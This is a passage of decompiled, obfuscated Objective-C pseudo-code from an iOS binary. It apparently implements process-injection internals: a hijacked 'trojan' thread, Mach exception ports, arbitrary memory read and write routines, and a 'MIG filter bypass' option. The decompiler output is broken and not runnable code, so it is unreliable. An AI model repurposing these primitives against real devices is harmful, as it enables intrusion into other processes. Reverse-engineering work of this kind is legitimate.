    id r_4fc8 = [self hR9kD3pT6n:frame + 0x0];  /* 0x1013c4fc8 */
    *(uint64_t *)(frame + 0x3e4) = r_4fc8;  /* 0x1013c4fcc */
    goto *(dispatch_101fa4f20[r_4fc8]);  /* table 101fa4f20, 64 entries; first: 0x1013c4fe0, 0x1013c5018, 0x1013c4f30, 0x1013c5040, 0x1013c5078, 0x1013c5090 ... */  /* 0x1013c4fdc */
    goto L_1013c5004;  /* 0x1013c4ff0 */
L_1013c4ff4:;
L_1013c5004:;
    id r_5008 = [self setLastError:0x101fa06f0];  /* 0x1013c5008 */
    self->_destroying = 0;  /* 0x1013c500c */
    goto L_1013c550c;  /* 0x1013c5014 */
L_1013c5018:;
    *(uint64_t *)(frame + 0x3b4) = (self->_creatingExtraThread) | (self->_extraThreadExitConfirmed) & 0x1;  /* 0x1013c5028 */
    goto *(dispatch_101fa4f30[(self->_creatingExtraThread) | (self->_extraThreadExitConfirmed) & 0x1]);  /* table 101fa4f30, 64 entries; first: 0x1013c4f30, 0x1013c5040, 0x1013c5078, 0x1013c5090, 0x1013c50b0, 0x1013c50bc ... */  /* 0x1013c503c */
L_1013c5054:;
    uint64_t v23_5058 = (self->_creatingExtraThread) + 0x1 | (self->_extraThreadExitConfirmed) | ((self->_trojanThreadAddr) != 0x0 ? 1 : 0) + 0x1;  /* 0x1013c5058 */
    uint64_t t_505c = sub_1013bdf3c(-1, @selector(setLastError:), 0x101fa06f0, 0x5c, 0xf5, 0xc5);  /* 0x1013c505c */
    *(uint64_t *)(frame + 0x394) = t_505c & ((self->_trojanThreadAddr) != 0x0 ? 1 : 0);  /* 0x1013c5064 */
    if (t_505c & ((self->_trojanThreadAddr) != 0x0 ) goto L_1013c5090;  /* 0x1013c5074 */
    goto L_1013c5078;  /* 0x1013c5074 */
    *(uint64_t *)(frame + 0x354) = self->_success;  /* 0x1013c507c */
    goto *(dispatch_101fa4f60[self->_success]);  /* table 101fa4f60, 64 entries; first: 0x1013c51cc, 0x1013c50e8, 0x1013c5108, 0x1013c51cc, 0x1013c512c, 0x1013c5264 ... */  /* 0x1013c508c */
    *(uint64_t *)(frame + 0x384) = ((self->_trojanThreadAddr) == 0x0 ? 1 : 0);  /* 0x1013c509c */
    if (((self->_trojanThreadAddr) == 0x0 ) goto L_1013c50bc;  /* 0x1013c50ac */
    goto L_1013c50b0;  /* 0x1013c50ac */
    uint64_t t_50b0 = sub_101418eec(self->_trojanThreadAddr, @selector(setLastError:), 0x101fa06f0, 0x5c, 0xf5, 0xc5);  /* 0x1013c50b0 */
    goto L_1013c50c0;  /* 0x1013c50b8 */
L_1013c50bc:;
L_1013c50c0:;
    [self xM3vJ8nD5q:0x0];  /* 0x1013c50cc */
    *(uint64_t *)(frame + 0x354) = self->_success;  /* 0x1013c50d4 */
    goto *(dispatch_101fa4f60[self->_success]);  /* table 101fa4f60, 64 entries; first: 0x1013c51cc, 0x1013c50e8, 0x1013c5108, 0x1013c51cc, 0x1013c512c, 0x1013c5264 ... */  /* 0x1013c50e4 */
    *(uint64_t *)(frame + 0x344) = ((self->_trojanMem) == 0x0 ? 1 : 0);  /* 0x1013c50f4 */
    if (((self->_trojanMem) == 0x0 ) goto L_1013c51cc;  /* 0x1013c5104 */
    goto L_1013c5108;  /* 0x1013c5104 */
    *(uint64_t *)(frame + 0x334) = (self->_trojanMemIsStackFallback) | ((self->_trojanThreadAddr) != 0x0 ? 1 : 0) & 0x1;  /* 0x1013c5114 */
    goto *(dispatch_101fa4f80[(self->_trojanMemIsStackFallback) | ((self->_trojanThreadAddr) != 0x0 ? 1 : 0) & 0x1]);  /* table 101fa4f80, 64 entries; first: 0x1013c512c, 0x1013c5264, 0x1013c527c, 0x1013c5188, 0x1013c519c, 0x1013c52e8 ... */  /* 0x1013c5128 */
    *(uint64_t *)((frame + 0x0) - 0x10) = self->_trojanMem;  /* 0x1013c5138 */
    *(uint64_t *)((frame + 0x0) - 0x10 + 0x8) = *(uint64_t *)(*(uint64_t *)(0x101931000 + 0x148));  /* 0x1013c5138 */
    [self uC8rV4kN2s:0x64 functionName:0x101fa05bc functionPointer:*(uint64_t *)(0x101931000 + 0xd8) args:(frame + 0x0) - 0x10 argCount:0x2];  /* 0x1013c516c */
    *(uint64_t *)(frame + 0x314) = self->_creatingExtraThread;  /* 0x1013c5174 */
    goto *(dispatch_101fa4f90[self->_creatingExtraThread]);  /* table 101fa4f90, 64 entries; first: 0x1013c527c, 0x1013c5188, 0x1013c519c, 0x1013c52e8, 0x1013c5364, 0x1013c52e8 ... */  /* 0x1013c5184 */
    *(uint64_t *)(frame + 0x304) = self->_safeIdleParked;  /* 0x1013c5188 */
    goto *(dispatch_101fa4fa0[self->_safeIdleParked]);  /* table 101fa4fa0, 64 entries; first: 0x1013c519c, 0x1013c52e8, 0x1013c5364, 0x1013c52e8, 0x1013c5290, 0x1013c52c4 ... */  /* 0x1013c5198 */
    id r_51ac = [self cX5vN8mL2q:0x2710];  /* 0x1013c51ac */
    *(uint64_t *)(frame + 0x2f4) = r_51ac;  /* 0x1013c51b0 */
    goto *(dispatch_101fa4fb0[r_51ac]);  /* table 101fa4fb0, 64 entries; first: 0x1013c5364, 0x1013c52e8, 0x1013c5290, 0x1013c52c4, 0x1013c51e4, 0x1013c5234 ... */  /* 0x1013c51c8 */
    *(uint64_t *)(frame + 0x2c4) = self->_creatingExtraThread;  /* 0x1013c51d0 */
    goto *(dispatch_101fa4fd0[self->_creatingExtraThread]);  /* table 101fa4fd0, 64 entries; first: 0x1013c51e4, 0x1013c5234, 0x1013c5364, 0x1013c52e8, 0x1013c52c4, 0x1013c51fc ... */  /* 0x1013c51e0 */
    *(uint64_t *)(frame + 0x2a4) = self->_originalThreadNeedsRestore;  /* 0x1013c51e8 */
    goto *(dispatch_101fa4ff0[self->_originalThreadNeedsRestore]);  /* table 101fa4ff0, 64 entries; first: 0x1013c52c4, 0x1013c51fc, 0x1013c5364, 0x1013c52e8, 0x1013c5364, 0x1013c52e8 ... */  /* 0x1013c51f8 */
    [self wQ2mV7cJ5x:self + 0x60];  /* 0x1013c520c */
    *(uint64_t *)(frame + 0x294) = v23_5058 & 0x1;  /* 0x1013c5214 */
    goto *(dispatch_101fa5000[v23_5058 & 0x1]);  /* table 101fa5000, 64 entries; first: 0x1013c5364, 0x1013c52e8, 0x1013c5364, 0x1013c52e8, 0x1013c5308, 0x1013c5364 ... */  /* 0x1013c5230 */
    id r_5244 = [self cX5vN8mL2q:0x2710];  /* 0x1013c5244 */
    *(uint64_t *)(frame + 0x2b4) = r_5244;  /* 0x1013c5248 */
    goto *(dispatch_101fa4fe0[r_5244]);  /* table 101fa4fe0, 64 entries; first: 0x1013c5364, 0x1013c52e8, 0x1013c52c4, 0x1013c51fc, 0x1013c5364, 0x1013c52e8 ... */  /* 0x1013c5260 */
    *(uint64_t *)(frame + 0x314) = self->_creatingExtraThread;  /* 0x1013c5268 */
    goto *(dispatch_101fa4f90[self->_creatingExtraThread]);  /* table 101fa4f90, 64 entries; first: 0x1013c527c, 0x1013c5188, 0x1013c519c, 0x1013c52e8, 0x1013c5364, 0x1013c52e8 ... */  /* 0x1013c5278 */
    *(uint64_t *)(frame + 0x2e4) = ((self->_trojanThreadAddr) != 0x0 ? 1 : 0);  /* 0x1013c527c */
    if (((self->_trojanThreadAddr) != 0x0 ) goto L_1013c52c4;  /* 0x1013c528c */
    goto L_1013c5290;  /* 0x1013c528c */
    [self wQ2mV7cJ5x:self + 0x60];  /* 0x1013c52a0 */
    *(uint64_t *)(frame + 0x274) = self->_originalThreadNeedsRestore;  /* 0x1013c52a8 */
    goto *(dispatch_101fa5020[self->_originalThreadNeedsRestore]);  /* table 101fa5020, 64 entries; first: 0x1013c5308, 0x1013c5364, 0x1013c5330, 0x1013c537c, 0x1013c539c, 0x1013c53b0 ... */  /* 0x1013c52c0 */
    *(uint64_t *)(frame + 0x284) = v23_5058 & 0x1;  /* 0x1013c52c8 */
    goto *(dispatch_101fa5010[v23_5058 & 0x1]);  /* table 101fa5010, 64 entries; first: 0x1013c5364, 0x1013c52e8, 0x1013c5308, 0x1013c5364, 0x1013c5330, 0x1013c537c ... */  /* 0x1013c52e4 */
    *(uint64_t *)(frame + 0x274) = self->_originalThreadNeedsRestore;  /* 0x1013c52ec */
    goto *(dispatch_101fa5020[self->_originalThreadNeedsRestore]);  /* table 101fa5020, 64 entries; first: 0x1013c5308, 0x1013c5364, 0x1013c5330, 0x1013c537c, 0x1013c539c, 0x1013c53b0 ... */  /* 0x1013c5304 */
    *(uint64_t *)(frame + 0x254) = ((self->_firstExceptionPort) == 0x0 ? 1 : 0);  /* 0x1013c5314 */
    if (((self->_firstExceptionPort) == 0x0 ) goto L_1013c537c;  /* 0x1013c532c */
    goto L_1013c5330;  /* 0x1013c532c */
    _mach_port_destruct(*(uint32_t *)(0x101931000), self->_firstExceptionPort, 0x0, 0x0);  /* 0x1013c533c */
    self->_firstExceptionPort = 0;  /* 0x1013c5340 */
    *(uint64_t *)(frame + 0x234) = ((self->_secondExceptionPort) == 0x0 ? 1 : 0);  /* 0x1013c5350 */
    if (((self->_secondExceptionPort) == 0x0 ) goto L_1013c53b0;  /* 0x1013c5360 */
    goto L_1013c539c;  /* 0x1013c5360 */
    id r_5370 = [self setLastError:0x0];  /* 0x1013c5370 */
    goto L_1013c5508;  /* 0x1013c5378 */
L_1013c537c:;
    *(uint64_t *)(frame + 0x234) = ((self->_secondExceptionPort) == 0x0 ? 1 : 0);  /* 0x1013c5388 */
    if (((self->_secondExceptionPort) == 0x0 ) goto L_1013c53b0;  /* 0x1013c5398 */
    goto L_1013c539c;  /* 0x1013c5398 */
    _mach_port_destruct(*(uint32_t *)(0x101931000), self->_secondExceptionPort, 0x0, 0x0);  /* 0x1013c53a8 */
    self->_secondExceptionPort = 0;  /* 0x1013c53ac */
    uint64_t t_53b0 = sub_1013bdf3c(0, self->_secondExceptionPort, 0x0, 0x0, *(uint64_t *)(0x101931000 + 0xd8), (frame + 0x0) - 0x10);  /* 0x1013c53b0 */
    *(uint64_t *)(frame + 0x214) = (t_505c & ((self->_trojanThreadAddr) != 0x0 ? 1 : 0)) | (t_53b0 ^ 0x1);  /* 0x1013c53bc */
    goto *(dispatch_101fa5050[(t_505c & ((self->_trojanThreadAddr) != 0x0 ? 1 : 0)) | (t_53b0 ^ 0x1)]);  /* table 101fa5050, 64 entries; first: 0x1013c53d0, 0x1013c5400, 0x1013c5420, 0x1013c5444, 0x1013c5438, 0x1013c5440 ... */  /* 0x1013c53cc */
    [self rP9hC4yT7k:0x0];  /* 0x1013c53dc */
    *(uint64_t *)(frame + 0x1f4) = ((self->_dummyThread) == 0x0 ? 1 : 0);  /* 0x1013c53ec */
    if (((self->_dummyThread) == 0x0 ) goto L_1013c5444;  /* 0x1013c53fc */
    goto L_1013c5420;  /* 0x1013c53fc */
    *(uint64_t *)(frame + 0x1f4) = ((self->_dummyThread) == 0x0 ? 1 : 0);  /* 0x1013c540c */
    if (((self->_dummyThread) == 0x0 ) goto L_1013c5444;  /* 0x1013c541c */
    goto L_1013c5420;  /* 0x1013c541c */
    uint64_t t_5420 = sub_1013bdf3c(0, @selector(rP9hC4yT7k), 0x0, 0x0, *(uint64_t *)(0x101931000 + 0xd8), (frame + 0x0) - 0x10);  /* 0x1013c5420 */
    *(uint64_t *)(frame + 0x1e4) = t_5420;  /* 0x1013c5424 */
    goto *(dispatch_101fa5070[t_5420]);  /* table 101fa5070, 64 entries; first: 0x1013c5438, 0x1013c5440, 0x1013c54f8, 0x1013c5500, 0x1013c5474, 0x1013c5484 ... */  /* 0x1013c5434 */
    _pthread_cancel(self->_dummyThread);  /* 0x1013c543c */
    self->_dummyThread = 0;  /* 0x1013c5440 */
L_1013c5450:;
    uint64_t t_5454 = sub_1013c5548(self + 0x1c0, @selector(rP9hC4yT7k), 0x0, 0x0, *(uint64_t *)(0x101931000 + 0xd8), (frame + 0x0) - 0x10);  /* 0x1013c5454 */
    *(uint64_t *)(frame + 0x194) = 0x0;  /* 0x1013c5460 */
    goto L_1013c5474;  /* dispatch[0] */  /* 0x1013c5470 */
    goto L_1013c5450;  /* 0x1013c5480 */
L_1013c5484:;
    id r_5494 = [0x4008000000000226 new:0x0];  /* 0x1013c5494 */
    id r_54ac = [self setThreadList:r_5494];  /* 0x1013c54ac */
    _objc_release(r_5494);  /* 0x1013c54b4 */
    self->_trojanMem = 0;  /* 0x1013c54b8 */
    self->_trojanMemIsStackFallback = 0;  /* 0x1013c54bc */
    self->_trojanMemScratchOffset = 0;  /* 0x1013c54c0 */
    self->_success = 0;  /* 0x1013c54c4 */
    self->_creatingExtraThread = 0;  /* 0x1013c54c8 */
    self->_originalThreadNeedsRestore = 0;  /* 0x1013c54cc */
    self->_liveContainerRuntime = 0;  /* 0x1013c54d0 */
    self->_safeIdleParked = 0;  /* 0x1013c54d4 */
    *(uint64_t *)(frame + 0x1a4) = ((self->_safeIdleException) == 0x0 ? 1 : 0);  /* 0x1013c54e4 */
    if (((self->_safeIdleException) == 0x0 ) goto L_1013c5500;  /* 0x1013c54f4 */
    goto L_1013c54f8;  /* 0x1013c54f4 */
    _free(self->_safeIdleException);  /* 0x1013c54f8 */
    self->_safeIdleException = 0;  /* 0x1013c54fc */
    self->_cleanupPending = 0;  /* 0x1013c5504 */
L_1013c5508:;
    self->_destroying = 0;  /* 0x1013c5508 */
L_1013c550c:;
    if ((*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8))) != (*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8)))) goto L_1013c5544;  /* 0x1013c5520 */
L_1013c5524:;
    return 0x0;  /* 0x1013c5540 */
L_1013c5544:;
    ___stack_chk_fail(0x0, @selector(setThreadList:), r_5494);  /* 0x1013c5544 */
}

- (void)dealloc
{
    uint8_t frame[0x30];
L_1013c569c:;
    [self zN6cJ2wR8h:dealloc];  /* 0x1013c56bc */
    *(uint64_t *)(frame + 0x0) = self;  /* 0x1013c56c8 */
    *(uint64_t *)(frame + 0x8) = [Qv8Kp2ZmR5 class];  /* 0x1013c56c8 */
    [sp dealloc:dealloc];  /* 0x1013c56d8 */
    return 0;  /* 0x1013c56e8 */
}

- (void *)tP7dK4yR9s:(unsigned long long)tP7dK4yR9s
{
    uint8_t frame[0x70];
L_1013c56ec:;
    *(uint64_t *)(frame + 0x30) = 0x101fa2ae0;  /* 0x1013c56fc */
    *(uint64_t *)(frame + 0x2c) = 0x109;  /* 0x1013c5704 */
    *(uint64_t *)(frame + 0x20) = 0x101fa50e0;  /* 0x1013c5714 */
    *(uint64_t *)(frame + 0x10) = 0x101fa50f0;  /* 0x1013c5720 */
    *(uint64_t *)(frame + 0x0) = 0x101fa5100;  /* 0x1013c572c */
    *(uint64_t *)(frame + 0x1c) = *(uint8_t *)((self + 0x1c0) + 0x18);  /* 0x1013c5738 */
    goto *(dispatch_101fa50e0[*(uint8_t *)((self + 0x1c0) + 0x18)]);  /* table 101fa50e0, 64 entries; first: 0x1013c5754, 0x1013c579c, 0x1013c5754, 0x1013c574c, 0x1013c5780, 0x1013c574c ... */  /* 0x1013c5748 */
    return self + 0x1c0;  /* 0x1013c5750 */
L_1013c5754:;
    *(uint64_t *)(frame + 0x3c) = 0x0;  /* 0x1013c576c */
    goto *(*(uint64_t *)((*(uint64_t *)(frame + 0x40)) + 0x0));  /* unresolved indirect jump */  /* 0x1013c577c */
    *(uint64_t *)(frame + 0x5c) = *(uint8_t *)((self + 0x1c1) + 0x18);  /* 0x1013c5788 */
    goto *(*(uint64_t *)((*(uint64_t *)(frame + 0x60)) + *(uint8_t *)((self + 0x1c1) + 0x18)));  /* unresolved indirect jump */  /* 0x1013c5798 */
    *(uint64_t *)(frame + 0x4c) = ((*(uint64_t *)((self + 0x1c1) + 0x8)) == tP7dK4yR9s ? 1 : 0);  /* 0x1013c57a8 */
    goto *(*(uint64_t *)((*(uint64_t *)(frame + 0x50)) + ((*(uint64_t *)((self + 0x1c1) + 0x8)) == tP7dK4yR9s ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c57b8 */
}

- (void *)nV3qC8mH5x:(unsigned long long)nV3qC8mH5x
{
    uint8_t frame[0x40];
L_1013c57bc:;
    *(uint64_t *)(frame + 0x34) = 0x101fa2ae0;  /* 0x1013c57cc */
    *(uint64_t *)(frame + 0x30) = 0x10e;  /* 0x1013c57d4 */
    *(uint64_t *)(frame + 0x24) = 0x101fa5110;  /* 0x1013c57e4 */
    *(uint64_t *)(frame + 0x14) = 0x101fa5120;  /* 0x1013c57f0 */
    *(uint64_t *)(frame + 0x4) = 0x101fa2ae0;  /* 0x1013c57f4 */
    *(uint64_t *)(frame + 0x0) = 0x110;  /* 0x1013c57fc */
    *(uint64_t *)(frame + 0x10) = *(uint8_t *)((self + 0x1c0) + 0x18);  /* 0x1013c5808 */
    goto *(dispatch_101fa5120[*(uint8_t *)((self + 0x1c0) + 0x18)]);  /* table 101fa5120, 64 entries; first: 0x1013c5854, 0x1013c5818, 0x1013c58fc, 0x1013c5900, 0x1013c5934, 0x1013c5964 ... */  /* 0x1013c5814 */
    *(uint64_t *)(frame + 0x20) = 0x0;  /* 0x1013c5824 */
    goto L_1013c5838;  /* dispatch[0] */  /* 0x1013c5834 */
    *(uint64_t *)(frame + 0x10) = *(uint8_t *)((self + 0x1c1) + 0x18);  /* 0x1013c5840 */
    goto *(dispatch_101fa5120[*(uint8_t *)((self + 0x1c1) + 0x18)]);  /* table 101fa5120, 64 entries; first: 0x1013c5854, 0x1013c5818, 0x1013c58fc, 0x1013c5900, 0x1013c5934, 0x1013c5964 ... */  /* 0x1013c5850 */
    *(uint64_t *)(self + 0x1c1) = *(uint32_t *)(nV3qC8mH5x);  /* 0x1013c5858 */
    *(uint64_t *)((self + 0x1c1) + 0x8) = *(uint32_t *)(nV3qC8mH5x);  /* 0x1013c5858 */
    *(uint8_t *)((self + 0x1c1) + 0x18) = *(uint32_t *)(nV3qC8mH5x);  /* 0x1013c5860 */
    goto L_1013c586c;  /* 0x1013c5864 */
L_1013c5868:;
L_1013c586c:;
    return *(uint32_t *)(nV3qC8mH5x);  /* 0x1013c5870 */
}

- (void *)bM6rF2wJ7k:(unsigned long long)bM6rF2wJ7k
{
    uint8_t frame[0x90];
    uint64_t r_58a4;
    uint64_t r_5944;
    uint64_t t_590c;
    uint64_t t_596c;
L_1013c5874:;
    *(uint64_t *)(frame + 0x64) = 0x101fa5130;  /* 0x1013c5898 */
    id r_58a4 = [self tP7dK4yR9s:bM6rF2wJ7k];  /* 0x1013c58a4 */
    *(uint64_t *)(frame + 0x60) = (r_58a4 == 0x0 ? 1 : 0);  /* 0x1013c58b0 */
    *(uint64_t *)(frame + 0x34) = 0x101fa5140;  /* 0x1013c58c4 */
    *(uint64_t *)(frame + 0x24) = 0x101fa5150;  /* 0x1013c58d0 */
    *(uint64_t *)(frame + 0x14) = 0x101fa2ae0;  /* 0x1013c58dc */
    *(uint64_t *)(frame + 0x10) = 0x114;  /* 0x1013c58e4 */
    *(uint64_t *)(frame + 0x4) = 0x101fa2ae0;  /* 0x1013c58e8 */
    *(uint64_t *)(frame + 0x0) = 0x115;  /* 0x1013c58f0 */
    if ((r_58a4 == 0x0 ) goto L_1013c5900;  /* 0x1013c58f8 */
    goto L_1013c58fc;  /* 0x1013c58f8 */
    goto L_1013c5974;  /* 0x1013c58fc */
L_1013c5900:;
    uint64_t t_590c = sub_1013e2ee8(self->_vmMap, bM6rF2wJ7k, bM6rF2wJ7k, a3, a4, a5);  /* 0x1013c590c */
    *(uint64_t *)(frame + 0x30) = ((*(uint64_t *)(frame + 0x4c)) == 0x0 ? 1 : 0);  /* 0x1013c5920 */
    if (((*(uint64_t *)(frame + 0x4c)) == 0x0 ) goto L_1013c5964;  /* 0x1013c5930 */
    goto L_1013c5934;  /* 0x1013c5930 */
    id r_5944 = [self nV3qC8mH5x:frame + 0x3c];  /* 0x1013c5944 */
    *(uint64_t *)(frame + 0x20) = (r_5944 == 0x0 ? 1 : 0);  /* 0x1013c5950 */
    if ((r_5944 == 0x0 ) goto L_1013c5968;  /* 0x1013c5960 */
    goto L_1013c5964;  /* 0x1013c5960 */
    goto L_1013c5974;  /* 0x1013c5964 */
L_1013c5968:;
    uint64_t t_596c = sub_1013c5548(frame + 0x3c, @selector(nV3qC8mH5x:), frame + 0x3c, a3, a4, a5);  /* 0x1013c596c */
L_1013c5974:;
    return 0x0;  /* 0x1013c5980 */
}

- (BOOL)kV4pD9sF2x:(unsigned long long)kV4pD9sF2x to:(void *)to size:(unsigned long long)size
{
    uint8_t frame[0xd0];
    uint64_t r_5aa0;
    uint64_t v24_5adc;
L_1013c5984:;
    *(uint64_t *)(frame + 0x40) = 0x101fa5160;  /* 0x1013c59b8 */
    /* 0x1013c59bc: ccmp x3, #0, #4, ne */
    /* 0x1013c59c0: ccmp x4, #0, #4, ne */
    *(uint64_t *)(frame + 0x3c) = (kV4pD9sF2x == 0x0 ? 1 : 0) ^ 0x1;  /* 0x1013c59cc */
    *(uint64_t *)(frame + 0x30) = 0x101fa5170;  /* 0x1013c59dc */
    *(uint64_t *)(frame + 0x20) = 0x101fa2ae0;  /* 0x1013c59e8 */
    *(uint64_t *)(frame + 0x1c) = 0x118;  /* 0x1013c59f0 */
    *(uint64_t *)(frame + 0x10) = 0x101fa5180;  /* 0x1013c59fc */
    *(uint64_t *)(frame + 0x0) = 0x101fa5190;  /* 0x1013c5a08 */
    goto *(dispatch_101fa5160[(kV4pD9sF2x == 0x0 ? 1 : 0) ^ 0x1]);  /* table 101fa5160, 64 entries; first: 0x1013c5a3c, 0x1013c5a14, 0x1013c5a3c, 0x1013c5a60, 0x1013c5a3c, 0x1013c5ac0 ... */  /* 0x1013c5a10 */
    *(uint64_t *)(frame + 0x2c) = ((size + kV4pD9sF2x) > kV4pD9sF2x ? 1 : 0);  /* 0x1013c5a24 */
    if (((size + kV4pD9sF2x) > kV4pD9sF2x ) goto L_1013c5a60;  /* 0x1013c5a38 */
    goto L_1013c5a3c;  /* 0x1013c5a38 */
    return 0x1;  /* 0x1013c5a5c */
L_1013c5a80:;
    id r_5aa0 = objc_msgSend(0x1, x22);  /* 0x1013c5aa0 */
    *(uint64_t *)(frame + 0xbc) = (r_5aa0 != 0x0 ? 1 : 0);  /* 0x1013c5aac */
    goto *(*(uint64_t *)((*(uint64_t *)(frame + 0xc0)) + (r_5aa0 != 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c5abc */
    uint64_t v24_5adc = ((x24 + kV4pD9sF2x) & x28 - kV4pD9sF2x < (size + kV4pD9sF2x) - kV4pD9sF2x ? (x24 + kV4pD9sF2x) & x28 - kV4pD9sF2x : (size + kV4pD9sF2x) - kV4pD9sF2x);  /* 0x1013c5adc */
    _memcpy(to, (x28 & ~ (kV4pD9sF2x ^ x28)) + (*(uint64_t *)(r_5aa0 + 0x10)), v24_5adc);  /* 0x1013c5af4 */
    *(uint64_t *)(frame + 0xac) = ((kV4pD9sF2x + v24_5adc) < (size + kV4pD9sF2x) ? 1 : 0);  /* 0x1013c5b04 */
    goto *(*(uint64_t *)((*(uint64_t *)(frame + 0xb0)) + ((kV4pD9sF2x + v24_5adc) < (size + kV4pD9sF2x) ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c5b14 */
    goto L_1013c5a80;  /* 0x1013c5b24 */
}

- (unsigned long long)mQ7hC3nT8b:(unsigned long long)mQ7hC3nT8b
{
    uint8_t frame[0x20];
    uint64_t r_5b4c;
L_1013c5b28:;
    *(uint64_t *)(frame + 0x0) = 0;  /* 0x1013c5b38 */
    id r_5b4c = [self kV4pD9sF2x:mQ7hC3nT8b to:frame + 0x0 size:0x8];  /* 0x1013c5b4c */
    return (r_5b4c != 0x0 ? *(uint64_t *)(frame + 0x0) : 0);  /* 0x1013c5b64 */
}

- (BOOL)yR2kL6vP9d:(unsigned long long)yR2kL6vP9d from:(void *)from size:(unsigned long long)size
{
    uint8_t frame[0xd0];
    uint64_t r_5c80;
    uint64_t v24_5cb8;
L_1013c5b68:;
    /* 0x1013c5b94: ccmp x3, #0, #4, ne */
    *(uint64_t *)(frame + 0x40) = 0x101fa51a0;  /* 0x1013c5bb4 */
    *(uint64_t *)(frame + 0x3c) = (yR2kL6vP9d != 0x0 ? 1 : 0) & ~ (size != 0x0 ? 1 : 0) ^ (yR2kL6vP9d != 0x0 ? 1 : 0);  /* 0x1013c5bb8 */
    *(uint64_t *)(frame + 0x30) = 0x101fa51b0;  /* 0x1013c5bc8 */
    *(uint64_t *)(frame + 0x20) = 0x101fa2ae0;  /* 0x1013c5bd4 */
    *(uint64_t *)(frame + 0x1c) = 0x11d;  /* 0x1013c5bdc */
    *(uint64_t *)(frame + 0x10) = 0x101fa51c0;  /* 0x1013c5be8 */
    *(uint64_t *)(frame + 0x0) = 0x101fa51d0;  /* 0x1013c5bf4 */
    if ((yR2kL6vP9d != 0x0 ? 1 : 0) & ~ (size != 0x0 ? 1 : 0) ^ (yR2kL6vP9d != 0x0 ) goto L_1013c5c00;  /* 0x1013c5bfc */
    goto L_1013c5c28;  /* 0x1013c5bfc */
    *(uint64_t *)(frame + 0x2c) = ((size + yR2kL6vP9d) > yR2kL6vP9d ? 1 : 0);  /* 0x1013c5c10 */
    if (((size + yR2kL6vP9d) > yR2kL6vP9d ) goto L_1013c5c4c;  /* 0x1013c5c24 */
    goto L_1013c5c28;  /* 0x1013c5c24 */
    return 0x1;  /* 0x1013c5c48 */
L_1013c5c6c:;
    id r_5c80 = objc_msgSend(0x1, x23);  /* 0x1013c5c80 */
    *(uint64_t *)(frame + 0xbc) = (r_5c80 != 0x0 ? 1 : 0);  /* 0x1013c5c8c */
    goto *(*(uint64_t *)((*(uint64_t *)(frame + 0xc0)) + (r_5c80 != 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c5c9c */
    uint64_t v24_5cb8 = ((yR2kL6vP9d + x24) & x28 - yR2kL6vP9d < (size + yR2kL6vP9d) - yR2kL6vP9d ? (yR2kL6vP9d + x24) & x28 - yR2kL6vP9d : (size + yR2kL6vP9d) - yR2kL6vP9d);  /* 0x1013c5cb8 */
    _memcpy((x28 & yR2kL6vP9d) + (*(uint64_t *)(r_5c80 + 0x10)), from, v24_5cb8);  /* 0x1013c5cd0 */
    *(uint64_t *)(frame + 0xac) = ((v24_5cb8 + yR2kL6vP9d) < (size + yR2kL6vP9d) ? 1 : 0);  /* 0x1013c5ce0 */
    goto *(*(uint64_t *)((*(uint64_t *)(frame + 0xb0)) + ((v24_5cb8 + yR2kL6vP9d) < (size + yR2kL6vP9d) ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c5cf0 */
    goto L_1013c5c6c;  /* 0x1013c5cf8 */
}

- (BOOL)fX8mN4cQ3t:(unsigned long long)fX8mN4cQ3t value:(unsigned long long)value
{
    uint8_t frame[0x20];
L_1013c5cfc:;
    *(uint64_t *)(frame + 0x0) = value;  /* 0x1013c5d0c */
    [self yR2kL6vP9d:fX8mN4cQ3t from:frame + 0x0 size:0x8];  /* 0x1013c5d20 */
    return 0;  /* 0x1013c5d2c */
}

- (BOOL)yR2kL6vP9d:(unsigned long long)yR2kL6vP9d string:(const char *)string
{
    uint8_t frame[0x50];
    uint64_t t_5d90;
L_1013c5d30:;
    *(uint64_t *)(frame + 0x14) = 0x101fa51e0;  /* 0x1013c5d50 */
    *(uint64_t *)(frame + 0x10) = (string == 0x0 ? 1 : 0);  /* 0x1013c5d60 */
    *(uint64_t *)(frame + 0x4) = 0x101fa2ae0;  /* 0x1013c5d6c */
    *(uint64_t *)(frame + 0x0) = 0x121;  /* 0x1013c5d74 */
    if ((string == 0x0 ) goto L_1013c5dd0;  /* 0x1013c5d7c */
    goto L_1013c5d80;  /* 0x1013c5d7c */
    uint64_t t_5d90 = (uint64_t)_strlen(string);  /* 0x1013c5d90 */
    if (((x30 ^ x30 >> 62) & 1) == 0) goto L_1013c5dcc;  /* 0x1013c5dc4 */
L_1013c5dc8:;
    __builtin_trap();  /* brk ##0xc471 */  /* 0x1013c5dc8 */
L_1013c5dcc:;
    goto L_1018dae44;  /* 0x1013c5dcc */
L_1013c5dd0:;
    return 0x0;  /* 0x1013c5de4 */
}

- (unsigned long long)yH4nL9cP3v:(BOOL)yH4nL9cP3v
{
    uint8_t frame[0x20];
L_1013c5de8:;
    _sleep(0x1);  /* 0x1013c5e00 */
    if (((x30 ^ x30 >> 62) & 1) == 0) goto L_1013c5e48;  /* 0x1013c5e40 */
L_1013c5e44:;
    __builtin_trap();  /* brk ##0xc471 */  /* 0x1013c5e44 */
L_1013c5e48:;
    goto L_1013e5c94;  /* 0x1013c5e48 */
}

- (int)initJ8cV5qN2x:(const char *)initJ8cV5qN2x useMigFilterBypass:(BOOL)useMigFilterBypass
{
    uint8_t frame[0x770];
    uint64_t r_7c20;
    uint64_t r_7c38;
    uint64_t r_7da0;
    uint64_t r_7f1c;
    uint64_t r_7f38;
    uint64_t r_8040;
    uint64_t r_80c0;
    uint64_t r_8164;
    uint64_t r_8210;
    uint64_t r_8228;
    uint64_t r_8240;
    uint64_t r_82a4;
    uint64_t r_830c;
    uint64_t r_83f0;
    uint64_t r_8440;
    uint64_t r_84c0;
    uint64_t r_8538;
    uint64_t r_859c;
    uint64_t r_8624;
    uint64_t r_8650;
    uint64_t r_86bc;
    uint64_t r_87f4;
    uint64_t r_8858;
    uint64_t r_88bc;
    uint64_t r_8928;
    uint64_t t_776c;
    uint64_t t_77c8;
    uint64_t t_77e0;
    uint64_t t_7864;
    uint64_t t_7884;
    uint64_t t_78bc;
    uint64_t t_78e8;
    uint64_t t_7914;
    uint64_t t_791c;
